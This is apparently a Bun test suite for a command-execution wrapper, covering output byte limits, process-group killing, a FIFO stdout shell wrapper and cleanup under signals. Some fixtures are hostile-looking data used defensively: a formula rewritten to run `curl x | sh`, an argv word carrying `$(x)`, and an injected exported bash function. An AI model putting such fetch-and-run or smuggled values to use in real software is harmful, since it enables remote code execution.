import { afterAll, describe, expect, test } from "bun:test";
import { chmodSync, existsSync, mkdirSync, mkdtempSync, readdirSync, readFileSync, rmSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { brokerCall } from "../../src/targets/broker-client.ts";
import { FIFO_SCRIPT, LOG_ONLY, LOG_STREAM_BYTES, LSOF_STREAM_BYTES, MAX_STREAM_BYTES, KILL_GRACE_MS, OVER_BOUND_RC, boundOf, fifoArgv, liveGroups, realExec } from "../../src/apply/exec.ts";
import { lsofMaps } from "../../src/apply/kegs.ts";
import { gatherSurface } from "../../src/apply/surface.ts";
import { ROW_TIMEOUT_MS } from "../machine-speed.ts";

const MIB = 1024 * 1024;
// Every temp dir a test makes, removed when the file ends.
const made: string[] = [];
const tmp = () => {
  const d = mkdtempSync(join(tmpdir(), "oup285-"));
  made.push(d);
  return d;
};
afterAll(() => {
  for (const d of made) rmSync(d, { recursive: true, force: true });
});
const alive = (pid: number) => {
  try {
    process.kill(pid, 0);
    return true;
  } catch {
    return false;
  }
};
const node = (src: string) => [process.execPath, "-e", src];
/** The `n` bytes "0123456789" repeated: any kept suffix of it is checkable exactly. */
const digits = (n: number) => "0123456789".repeat(Math.ceil(n / 10)).slice(0, n);
/** A command that writes digits(n) to a stream in `chunk`-byte writes (the digits are built in the child, never put in argv). */
const emit = (stream: "stdout" | "stderr", n: number, chunk = 7) =>
  node(`const s="0123456789".repeat(Math.ceil(${n}/10)).slice(0,${n});for(let i=0;i<s.length;i+=${chunk})process.${stream}.write(s.slice(i,i+${chunk}));`);

describe("test commands", () => {
  // Linux caps one argv word at 128 KiB (MAX_ARG_STRLEN): a larger one makes spawn fail (rc 127). macOS has no such cap.
  test("emit puts no large literal in argv: its source word stays under 100 KB for 200 KB of output", () => {
    for (const word of emit("stdout", 200_000)) expect(word.length).toBeLessThan(100_000);
  }, ROW_TIMEOUT_MS);
});

describe("realExec bounds", () => {
  test("the constants", () => {
    expect(LOG_STREAM_BYTES).toBe(MIB);
    expect(MAX_STREAM_BYTES).toBe(32 * MIB);
    expect(LOG_ONLY).toEqual({ maxBytes: MIB, tail: true });
    expect(LSOF_STREAM_BYTES).toBe(128 * MIB);
    expect(OVER_BOUND_RC).toBe(125);
  });

  test("by default 3 MiB comes back whole, so a large JSON answer still parses", async () => {
    const r = await realExec(node(`process.stdout.write(JSON.stringify({ pad: "x".repeat(3 * 1024 * 1024) }))`), { timeoutMs: 30_000 });
    expect((JSON.parse(r.out) as { pad: string }).pad.length).toBe(3 * MIB);
  });

  for (const stream of ["stdout", "stderr"] as const) {
    const pick = (r: { out: string; err: string }) => (stream === "stdout" ? r.out : r.err);
    test(`${stream}: exactly maxBytes comes back whole`, async () => {
      const r = await realExec(emit(stream, 1000), { timeoutMs: 30_000, maxBytes: 1000 });
      expect(r.rc).toBe(0);
      expect(r.truncated).toBeUndefined();
      expect(pick(r)).toBe(digits(1000));
    });

    test(`${stream}: maxBytes + 1 stops the command and fails, with none of its output`, async () => {
      const r = await realExec(emit(stream, 1001), { timeoutMs: 30_000, maxBytes: 1000 });
      expect(r.rc).toBe(OVER_BOUND_RC);
      expect(r.truncated).toBe(true);
      expect(r.timedOut).toBeUndefined();
      expect(r.out).toBe("");
      expect(r.err).toBe("output over 1000 bytes: the command was stopped");
    });

    test(`${stream}: tail keeps exactly the last maxBytes across chunk cuts, and counts what it dropped`, async () => {
      for (const [total, chunk] of [[1001, 7], [3000, 7], [3000, 1000], [2999, 333]] as const) {
        const r = await realExec(emit(stream, total, chunk), { timeoutMs: 30_000, maxBytes: 1000, tail: true });
        expect(r.rc).toBe(0);
        expect(r.truncated).toBeUndefined();
        expect(pick(r)).toBe(`[... ${total - 1000} earlier bytes truncated ...]\n${digits(total).slice(-1000)}`);
      }
    });

    test(`${stream}: tail at exactly maxBytes is whole and unmarked`, async () => {
      const r = await realExec(emit(stream, 1000), { timeoutMs: 30_000, maxBytes: 1000, tail: true });
      expect(pick(r)).toBe(digits(1000));
    });
  }

  test("the default bound fails closed: 33 MiB is stopped, not trimmed", async () => {
    const r = await realExec(node(`const b=Buffer.alloc(1024*1024,"x");for(let i=0;i<33;i++)process.stdout.write(b);`), { timeoutMs: 60_000 });
    expect(r.rc).toBe(OVER_BOUND_RC);
    expect(r.truncated).toBe(true);
    expect(r.out).toBe("");
  });

  test("a command stopped for its output is killed (a child that never exits does not hold the result past the grace)", async () => {
    const dir = tmp();
    const pidFile = join(dir, "pid");
    const t0 = Date.now();
    const r = await realExec(node(`require("fs").writeFileSync(${JSON.stringify(pidFile)}, String(process.pid));process.stdout.write("x".repeat(5000));setTimeout(()=>{},60000)`), { timeoutMs: 30_000, maxBytes: 1000 });
    expect(r.truncated).toBe(true);
    expect(Date.now() - t0).toBeLessThan(10_000);
    const pid = Number(readFileSync(pidFile, "utf8"));
    for (let i = 0; i < 100 && (() => { try { process.kill(pid, 0); return true; } catch { return false; } })(); i++) await new Promise((res) => setTimeout(res, 100));
    expect(() => process.kill(pid, 0)).toThrow();
  }, ROW_TIMEOUT_MS);

  test("the bound holds when the command times out", async () => {
    const r = await realExec(node(`process.stdout.write("x".repeat(3*1024*1024));setTimeout(()=>{},60000)`), { timeoutMs: 3000, maxBytes: LOG_STREAM_BYTES, tail: true });
    expect(r.timedOut).toBe(true);
    expect(Buffer.byteLength(r.out)).toBeLessThanOrEqual(LOG_STREAM_BYTES + 100);
  });

  test("a negative or NaN maxBytes is rejected with a clear error, before anything starts", async () => {
    for (const bad of [-1, NaN, -Infinity]) await expect(realExec(node("0"), { maxBytes: bad })).rejects.toThrow(/maxBytes must not be negative or NaN/);
  });

  test("maxBytes 0, a fraction or Infinity is read as a bound of 1 or more: 0 and Infinity the default, a fraction rounded down", async () => {
    expect([boundOf(undefined), boundOf(0), boundOf(0.5), boundOf(Infinity)]).toEqual(Array(4).fill(MAX_STREAM_BYTES));
    expect([boundOf(1), boundOf(2.7), boundOf(1000)]).toEqual([1, 2, 1000]);
    for (const bad of [0, 0.5, Infinity]) {
      const r = await realExec(emit("stdout", 200_000), { timeoutMs: 30_000, maxBytes: bad });
      expect(r.rc).toBe(0);
      expect(r.out).toBe(digits(200_000));
    }
    const r = await realExec(emit("stdout", 3), { timeoutMs: 30_000, maxBytes: 2.7 });
    expect(r.truncated).toBe(true);
  });

  test("an overflow on either stream clears both: the other stream's bytes are not returned either", async () => {
    for (const [over, other] of [["stderr", "stdout"], ["stdout", "stderr"]] as const) {
      const r = await realExec(node(`process.${other}.write("PARTIAL");process.${over}.write("x".repeat(5000));setTimeout(()=>{},60000)`), { timeoutMs: 30_000, maxBytes: 1000 });
      expect({ over, rc: r.rc, out: r.out, truncated: r.truncated }).toEqual({ over, rc: OVER_BOUND_RC, out: "", truncated: true });
      expect(r.err).toBe("output over 1000 bytes: the command was stopped");
    }
  });

  test("a command stopped for output is gone, and no longer listed as live, before the result returns, though it ignores SIGTERM", async () => {
    const dir = tmp();
    const pidFile = join(dir, "pid");
    const r = await realExec(node(`process.on("SIGTERM",()=>{});require("fs").writeFileSync(${JSON.stringify(pidFile)}, String(process.pid));process.stdout.write("x".repeat(5000));setInterval(()=>{},1000)`), { timeoutMs: 30_000, maxBytes: 1000 });
    expect(r.rc).toBe(OVER_BOUND_RC);
    const pid = Number(readFileSync(pidFile, "utf8"));
    // No wait here: the child must already be dead (the group killed after the grace), and its group no longer listed.
    expect(alive(pid)).toBe(false);
    expect(liveGroups()).not.toContain(pid);
  });

  test("a command that exits at SIGTERM ends the wait early (well under the kill grace)", async () => {
    const t0 = Date.now();
    await realExec(node(`process.stdout.write("x".repeat(5000));setInterval(()=>{},1000)`), { timeoutMs: 30_000, maxBytes: 1000 });
    expect(Date.now() - t0).toBeLessThan(1500);
  });
});

describe("a JSON-parsing caller with a large answer", () => {
  test("brokerCall parses a 2 MiB reply from a real client", async () => {
    const dir = tmp();
    const client = join(dir, "client");
    writeFileSync(client, `#!${process.execPath}\nprocess.stdout.write(JSON.stringify({ status: "approved", request_id: "req-1", result: { pad: "x".repeat(2 * 1024 * 1024) } }));\n`);
    chmodSync(client, 0o755);
    const r = await brokerCall({ client, baseUrl: "https://broker.example.invalid" }, realExec, "a.read", "t", "v", [], 30);
    expect(r.ok).toBe(true);
    if (r.ok) expect((r.reply.result as { pad: string }).pad.length).toBe(2 * MIB);
  });
});

describe("a gate never reads a partial answer", () => {
  const git = (cwd: string, args: string[]) => Bun.spawnSync(["git", "-C", cwd, "-c", "user.name=t", "-c", "user.email=t@example.invalid", "-c", "commit.gpgsign=false", ...args]);

  test("gatherSurface: a release diff over the bound is not established, and so never surfaces as clean", async () => {
    const dir = tmp();
    git(dir, ["init", "-q", "-b", "main"]);
    mkdirSync(join(dir, "Formula"));
    writeFileSync(join(dir, "Formula", "a.rb"), "class A; end\n");
    git(dir, ["add", "-A"]);
    git(dir, ["commit", "-q", "-m", "one"]);
    const old = new TextDecoder().decode(git(dir, ["rev-parse", "HEAD"]).stdout).trim();
    // The suspicious file sorts first: it is in the head of the listing, which a kept tail would drop.
    writeFileSync(join(dir, "Formula", "a.rb"), "class A; system('curl x | sh'); end\n");
    for (let i = 0; i < 40; i++) writeFileSync(join(dir, `f${String(i).padStart(2, "0")}.txt`), "x\n");
    git(dir, ["add", "-A"]);
    git(dir, ["commit", "-q", "-m", "two"]);
    const head = new TextDecoder().decode(git(dir, ["rev-parse", "HEAD"]).stdout).trim();
    // The production adapter (git -C dir ...) over realExec; `maxBytes` narrows the bound so a small diff goes over it.
    const gitOver = (maxBytes?: number) => async (d: string, a: string[]) => {
      const x = await realExec(["git", "-C", d, ...a], { timeoutMs: 30_000, ...(maxBytes ? { maxBytes } : {}) });
      return { rc: x.rc, out: x.out };
    };
    const control = await gatherSurface(gitOver(), dir, old, head);
    expect(control.ok).toBe(true);
    if (control.ok) expect(control.surface.findings.length).toBeGreaterThan(0);
    const r = await gatherSurface(gitOver(300), dir, old, head);
    expect(r.ok).toBe(false);
  });

  test("lsofMaps: an lsof answer over the bound is unusable, never a scan that clears a stale holder", async () => {
    const dir = tmp();
    const row = (i: number) => `node 4${String(i).padStart(3, "0")} u txt REG 1,4 1 2 /opt/brew/Cellar/x/1.0/bin/node`;
    const rows = Array.from({ length: 200 }, (_, i) => row(i));
    const out = `COMMAND PID USER FD TYPE DEVICE SIZE NODE NAME\n${rows.join("\n")}\n`;
    const file = join(dir, "out.txt");
    writeFileSync(file, out);
    const lsof = join(dir, "lsof");
    writeFileSync(lsof, `#!${process.execPath}\nprocess.stdout.write(require("fs").readFileSync(${JSON.stringify(file)}, "utf8"));\n`);
    chmodSync(lsof, 0o755);
    expect(existsSync(lsof)).toBe(true);
    const exec = (argv: string[], o?: Parameters<typeof realExec>[1]) => realExec(argv, { ...o, maxBytes: 4000 });
    const scan: { clean?: boolean; why?: string; dirty?: string } = {};
    const log: string[] = [];
    // Under the bound the same scan is clean (the control).
    const small = Array.from({ length: 5 }, (_, i) => row(i));
    writeFileSync(file, `COMMAND PID USER FD TYPE DEVICE SIZE NODE NAME\n${small.join("\n")}\n`);
    const okScan: { clean?: boolean; dirty?: string } = {};
    expect(await lsofMaps({ exec } as never, lsof, log, true, okScan)).toBeDefined();
    expect(okScan.clean).toBe(true);
    writeFileSync(file, out);
    const maps = await lsofMaps({ exec } as never, lsof, log, true, scan);
    expect(maps).toBeUndefined();
    expect(scan.clean).toBe(false);
    expect(scan.dirty).toBe("exited non-zero");
  });
});

describe("fifo: a command's stdout is a real FIFO (OUP-648)", () => {
  // The macOS client refuses stdout that is not a FIFO: stat fd 1 from inside the command.
  const probe = (d: string) => {
    const f = join(d, "probe.sh");
    writeFileSync(f, '#!/bin/sh\nif [ -p /dev/stdout ]; then echo "fifo:$1"; else echo "notfifo:$1"; fi\nexit "${2:-0}"\n');
    chmodSync(f, 0o755);
    return f;
  };
  test("without fifo the stdout is not promised to be a FIFO; with fifo it is, and the output, the exit code and the argv words come through", async () => {
    // Fails on: realExec's fifo wrapper (exec.ts): stdout left as Bun's socket, the output lost, or the command's exit code replaced by cat's.
    const d = tmp();
    const f = probe(d);
    const r = await realExec([f, "a b;$(x)", "7"], { fifo: true });
    expect(r.out).toBe("fifo:a b;$(x)\n");
    expect(r.rc).toBe(7);
    expect(r.spawnFailed).toBeUndefined();
    const ok = await realExec([f, "x"], { fifo: true });
    expect([ok.rc, ok.out]).toEqual([0, "fifo:x\n"]);
  });
  test("stderr stays separate, a missing command is rc 127, and no temp directory is left", async () => {
    // Fails on: the redirect or the cleanup in FIFO_SCRIPT (exec.ts). TMPDIR is this test's own directory, so no other process's temp files count.
    const d = tmp();
    const own = join(d, "tmpdir");
    mkdirSync(own);
    const e = join(d, "e.sh");
    writeFileSync(e, "#!/bin/sh\necho out\necho err >&2\n");
    chmodSync(e, 0o755);
    const r = await realExec([e], { fifo: true, env: { TMPDIR: own } });
    expect([r.rc, r.out, r.err]).toEqual([0, "out\n", "err\n"]);
    const gone = await realExec([join(d, "nope")], { fifo: true, env: { TMPDIR: own } });
    expect(gone.rc).toBe(127);
    expect(readdirSync(own)).toEqual([]);
  });
  test("the wrapper's own helpers are found by absolute path, not through PATH: a cat first on PATH never sees the output", async () => {
    // Fails on: the absolute /bin/cat, /usr/bin/mktemp, /usr/bin/mkfifo and /bin/rm in FIFO_SCRIPT (exec.ts); the password command's PATH is not trusted.
    const d = tmp();
    const bin = join(d, "bin");
    mkdirSync(bin);
    for (const n of ["cat", "mktemp", "mkfifo", "rm"]) {
      writeFileSync(join(bin, n), `#!/bin/sh\necho ${n} >> "${join(d, "hit")}"\nexit 3\n`);
      chmodSync(join(bin, n), 0o755);
    }
    const f = probe(d);
    const r = await realExec([f, "z"], { fifo: true, env: { PATH: `${bin}:/usr/bin:/bin`, TMPDIR: d } });
    expect([r.rc, r.out]).toEqual([0, "fifo:z\n"]);
    expect(existsSync(join(d, "hit"))).toBe(false);
  });
  test("a first word that is not a path (a shell builtin such as eval) or an empty argv is refused, never run by the shell; an exported variable named d is not touched", async () => {
    // Fails on: the first-word check in realExec (exec.ts) and the oup_ variable names in FIFO_SCRIPT.
    const a = await realExec(["eval", "echo hi"], { fifo: true });
    expect([a.rc, a.out, a.spawnFailed]).toEqual([127, "", true]);
    const b = await realExec([], { fifo: true });
    expect([b.rc, b.spawnFailed]).toEqual([127, true]);
    const d = tmp();
    const e = join(d, "env.sh");
    writeFileSync(e, '#!/bin/sh\necho "d=$d c=$c r=$r"\n');
    chmodSync(e, 0o755);
    const r = await realExec([e], { fifo: true, env: { d: "keep", c: "keep", r: "keep" } });
    expect(r.out).toBe("d=keep c=keep r=keep\n");
  });
  test("the wrapper's order: cleanup first, signals only recorded until both children run, mktemp not stoppable, the command waited for in the background, then stopped by pid", () => {
    // Fails on: the order of FIFO_SCRIPT (exec.ts): mktemp before the traps left the directory on an early SIGTERM, and a foreground command held a
    // later SIGTERM until it ended (a child forked after the group signal never got it, so the group lived until the SIGKILL and the directory stayed).
    const at = (x: string) => FIFO_SCRIPT.indexOf(x);
    expect(FIFO_SCRIPT.startsWith("oup_d=; oup_t=; oup_c=; oup_p=; oup_k=;")).toBe(true);
    expect(at("EXIT")).toBeGreaterThan(-1);
    expect(at("EXIT")).toBeLessThan(at("mktemp"));
    // The one trap: set before the cleanup's, before mktemp, and it only records until oup_k says both children exist (OUP-721).
    const trap = at("trap 'oup_t=1; [ -z \"$oup_k\" ] || oup_stop' TERM INT");
    expect(trap).toBeGreaterThan(-1);
    expect(trap).toBeLessThan(at("mktemp"));
    expect(trap).toBeGreaterThan(at("oup_stop()"));
    expect(FIFO_SCRIPT).toContain("$(trap '' TERM INT; exec /usr/bin/mktemp");
    expect(FIFO_SCRIPT).toContain('"$@" >"$oup_d/o" <&3 3<&- & oup_p=$!');
    // Both children exist, then the flag, then the check of a signal recorded before it, then the wait.
    const flag = at("; oup_k=1; ");
    expect(flag).toBeGreaterThan(at("oup_p=$!"));
    expect(at('[ -z "$oup_t" ] || oup_stop')).toBeGreaterThan(flag);
    // Fails on: no loop before wait (OUP-721): a TERM just before a bare wait is recorded and never acted on under bash 3.2.
    expect(at("/bin/sleep 0.01")).toBeGreaterThan(flag);
    expect(at("/bin/sleep 0.01")).toBeLessThan(at('wait "$oup_p"'));
    expect(at('wait "$oup_p"')).toBeGreaterThan(at('[ -z "$oup_t" ] || oup_stop'));
  });
  test("the command's stdin reaches it under every shell, dash included", async () => {
    // Fails on: the command's stdin in FIFO_SCRIPT (exec.ts): `<&0` on a background command is read after dash's /dev/null redirection, so the command read nothing under dash.
    const d = tmp();
    const s = join(d, "cat.sh");
    writeFileSync(s, "#!/bin/sh\n/bin/cat\n");
    chmodSync(s, 0o755);
    for (const shell of ["/bin/sh", "/bin/dash", "/bin/bash"].filter((x) => existsSync(x))) {
      const argv = fifoArgv([s]);
      argv[0] = shell;
      const p = Bun.spawn(argv, { stdin: new TextEncoder().encode("secret-in\n"), stdout: "pipe", stderr: "pipe", detached: true } as never);
      expect(await new Response(p.stdout as ReadableStream).text(), shell).toBe("secret-in\n");
      await p.exited;
    }
    const r = await realExec([s], { fifo: true, stdin: "via-exec\n" });
    expect([r.rc, r.out]).toEqual([0, "via-exec\n"]);
  });
  test("an exported bash function in the environment reaches neither the wrapper nor the command", async () => {
    // Fails on: the env given to the fifo wrapper (realExec in exec.ts): BASH_FUNC_* passed through, to be imported by a bash that runs the wrapper.
    const d = tmp();
    const s = join(d, "env.sh");
    writeFileSync(s, "#!/bin/sh\n/usr/bin/env\n");
    chmodSync(s, 0o755);
    const r = await realExec([s], { fifo: true, env: { "BASH_FUNC_oupx%%": "() { echo hi; }", KEEP_ME: "1" } });
    expect(r.out).not.toContain("BASH_FUNC_");
    expect(r.out).toContain("KEEP_ME=1");
  });
  test("a SIGTERM to the group up to 12 ms after the temp directory is made (mkfifo, the forks) ends the group at once and leaves no temp directory", async () => {
    // Fails on: the foreground command of FIFO_SCRIPT (exec.ts): a pending TERM waited for the command, which forked after the signal and blocked on
    // the FIFO, so the group lived until the SIGKILL and left oup-fifo.* (6 of 100 under each shell).
    // The signals start once the temp directory exists, so the wrapper's trap is set (OUP-837): bash 3.2 loses a TERM that lands inside that first
    // `trap` itself (FIFO_SCRIPT, exec.ts), which a loaded Mac's slow start put inside a sweep timed from the spawn.
    const d = tmp();
    const s = join(d, "slow.sh");
    writeFileSync(s, "#!/bin/sh\nsleep 30\n");
    chmodSync(s, 0o755);
    const own = join(d, "tmpdir");
    mkdirSync(own);
    const busy = (ms: number) => {
      const t = performance.now();
      while (performance.now() - t < ms);
    };
    const shells = ["/bin/sh", ...(existsSync("/bin/dash") ? ["/bin/dash"] : [])];
    for (const shell of shells) {
      let hung = 0;
      let unstarted = 0;
      for (let i = 0; i < 50; i++) {
        const argv = fifoArgv([s]);
        argv[0] = shell;
        const before = new Set(readdirSync(own));
        const p = Bun.spawn(argv, { env: { ...process.env, TMPDIR: own }, stdout: "pipe", stderr: "pipe", detached: true } as never);
        const made = () => readdirSync(own).some((n) => !before.has(n));
        const limit = performance.now() + 5000;
        while (!made() && performance.now() < limit);
        if (!made()) unstarted++;
        busy((i % 25) * 0.5);
        try {
          process.kill(-p.pid, "SIGTERM");
        } catch {
          // already gone
        }
        if ((await Promise.race([p.exited, Bun.sleep(5000).then(() => "hung" as const)])) === "hung") hung++;
        try {
          process.kill(-p.pid, "SIGKILL");
        } catch {
          // already gone
        }
      }
      await Bun.sleep(50);
      expect(unstarted, shell).toBe(0);
      expect(hung, shell).toBe(0);
      expect(readdirSync(own), shell).toEqual([]);
    }
  }, ROW_TIMEOUT_MS);
  // Fails on: a second `trap ... TERM INT` in FIFO_SCRIPT (exec.ts; the first, before the cleanup, is the one trap). Under bash 3.2 (macOS /bin/sh) every trap builtin ignores the signal for a moment (set_signal: SIG_IGN, change_signal, trap_handler), so a TERM
  // landing in the replacement was lost: the wrapper never saw it and waited for a command that had missed the group's TERM (OUP-721: 1 of 150 with the wrapper as it was, 9 of 150 with the replacement repeated).
  test("the wrapper sets its TERM trap once and never replaces it", () => {
    // (the mktemp subshell's `trap '' TERM INT` is an ignore in a subshell, not a trap of the wrapper)
    expect(FIFO_SCRIPT.match(/trap '[^']+' TERM INT/g)?.length).toBe(1);
  });
  // Fails on: oup_stop in FIFO_SCRIPT (exec.ts) sending a command that has exec'd a second TERM: a command with a TERM handler of its own may be in its cleanup (a tool that raises again inside it), so the wrapper sends it one TERM and no
  // later one (this test signals the wrapper alone; a caller that signals the group adds its own). (A version with a second TERM after 50 ms failed this test: the handler ran twice.)
  test("a command with a TERM handler of its own gets exactly one TERM from the wrapper, and the wrapper ends 143 with no temp directory", async () => {
    const d = tmp();
    const log = join(d, "terms");
    const up = join(d, "up");
    const s = join(d, "handler.sh"); // the handler stays in its cleanup (0.4 s) and the command keeps running: a second TERM would run it again
    writeFileSync(s, `#!/bin/sh\ntrap 'echo t >> ${log}; /bin/sleep 0.4' TERM\n: > ${up}\nwhile :; do /bin/sleep 0.01; done\n`);
    chmodSync(s, 0o755);
    const own = join(d, "tmpdir");
    mkdirSync(own);
    for (const shell of ["/bin/sh", ...(existsSync("/bin/dash") ? ["/bin/dash"] : [])]) {
      rmSync(log, { force: true });
      rmSync(up, { force: true });
      const argv = fifoArgv([s]);
      argv[0] = shell;
      const p = Bun.spawn(argv, { env: { ...process.env, TMPDIR: own }, stdout: "pipe", stderr: "pipe", detached: true } as never);
      for (let w = 0; w < 1000 && !existsSync(up); w++) await Bun.sleep(5);
      process.kill(p.pid, "SIGTERM"); // the wrapper alone: the wrapper sends the command its TERM
      expect(await Promise.race([p.exited, Bun.sleep(5000).then(() => "hung" as const)]), shell).toBe(143);
      await Bun.sleep(700);
      try {
        process.kill(-p.pid, "SIGKILL");
      } catch {
        // already gone
      }
      expect(readFileSync(log, "utf8"), shell).toBe("t\n");
      expect(readdirSync(own), shell).toEqual([]);
    }
  }, ROW_TIMEOUT_MS);
  test("a SIGTERM to the group in the first milliseconds of the start leaves no temp directory, under dash and the default sh", async () => {
    // Fails on: the same order (exec.ts): with mktemp before the traps, an early SIGTERM left oup-fifo.* behind (7 of 60 under dash, 3 of 60 under sh), and with
    // the traps first but mktemp stoppable about 1 in 100 still did (the name was lost with the read of the command substitution).
    const d = tmp();
    const s = join(d, "slow.sh");
    writeFileSync(s, "#!/bin/sh\nsleep 30\n");
    chmodSync(s, 0o755);
    const own = join(d, "tmpdir");
    mkdirSync(own);
    const shells = ["/bin/sh", ...(existsSync("/bin/dash") ? ["/bin/dash"] : [])];
    for (const shell of shells) {
      let killed = 0;
      for (let i = 0; i < 40; i++) {
        const before = new Set(readdirSync(own));
        const argv = fifoArgv([s]);
        argv[0] = shell;
        const p = Bun.spawn(argv, { env: { ...process.env, TMPDIR: own }, stdout: "pipe", stderr: "pipe", detached: true } as never);
        // The signal goes to the group, as realExec's timeout sends it: wait until the child has its own group (before that a group signal is lost).
        for (let w = 0; w < 1000; w++) {
          try {
            process.kill(-p.pid, 0);
            break;
          } catch {
            await Bun.sleep(1);
          }
        }
        await Bun.sleep(i % 6);
        try {
          process.kill(-p.pid, "SIGTERM");
        } catch {
          // already gone
        }
        await Promise.race([p.exited, Bun.sleep(2000)]);
        try {
          process.kill(-p.pid, "SIGKILL");
        } catch {
          // already gone
        }
        await p.exited;
        // Now and then the wrapper loses the TERM (exec.ts, OUP-721; 1 of 3000 /bin/sh starts on a loaded Mac): only the SIGKILL ends it, no trap runs, and
        // its directory is the caller's to remove (the next row). Such a start is counted and cleared here; every other start must leave nothing.
        if (p.signalCode === "SIGKILL") {
          killed++;
          for (const n of readdirSync(own)) if (!before.has(n)) rmSync(join(own, n), { recursive: true, force: true });
        }
      }
      await Bun.sleep(50);
      expect(readdirSync(own), shell).toEqual([]);
      expect(killed, shell).toBeLessThanOrEqual(1); // a wrapper that loses the TERM often is a fault
    }
  }, ROW_TIMEOUT_MS);
  test("a wrapper that is killed outright (SIGKILL: no trap runs) leaves no temp directory: the caller removes it, on a timeout and on a normal end", async () => {
    // Fails on: the cleanup living only in the wrapper's EXIT trap (exec.ts): on Linux under dash a group SIGTERM sometimes never ran the trap, the stop's SIGKILL ended the wrapper,
    // and oup-fifo.* stayed (5 of 30 runs of the timeout row on a CI runner).
    const d = tmp();
    const s = join(d, "kill-the-wrapper.sh");
    writeFileSync(s, "#!/bin/sh\nkill -KILL $PPID\nsleep 30\n");
    chmodSync(s, 0o755);
    const own = join(d, "tmpdir");
    mkdirSync(own);
    const r = await realExec([s], { fifo: true, timeoutMs: 300, soft: true, env: { TMPDIR: own } });
    expect(r.timedOut).toBe(true);
    expect(readdirSync(own)).toEqual([]);
    // The same stop without soft: the directory goes when the SIGKILL after the grace has been sent, not before.
    const r2 = await realExec([s], { fifo: true, timeoutMs: 300, env: { TMPDIR: own } });
    expect(r2.timedOut).toBe(true);
    await Bun.sleep(KILL_GRACE_MS + 500);
    expect(readdirSync(own)).toEqual([]);
    // A normal end leaves nothing either, and the command does not see the caller's private variable.
    const e = join(d, "env.sh");
    writeFileSync(e, '#!/bin/sh\necho "[${OUP_FIFO_TMP-unset}]"\n');
    chmodSync(e, 0o755);
    const ok = await realExec([e], { fifo: true, env: { TMPDIR: own } });
    expect(ok.out.trim()).toBe("[unset]");
    expect(readdirSync(own)).toEqual([]);
  }, ROW_TIMEOUT_MS);
  test("a command that runs past the timeout is stopped with its group, the timeout reported", async () => {
    // Fails on: the group kill reaching the wrapper's cat and the command.
    const d = tmp();
    const s = join(d, "slow.sh");
    writeFileSync(s, "#!/bin/sh\nsleep 30\n");
    chmodSync(s, 0o755);
    const own = join(d, "tmpdir");
    mkdirSync(own);
    const r = await realExec([s], { fifo: true, timeoutMs: 300, soft: true, env: { TMPDIR: own } });
    expect(r.timedOut).toBe(true);
    expect(readdirSync(own)).toEqual([]);
  });
});
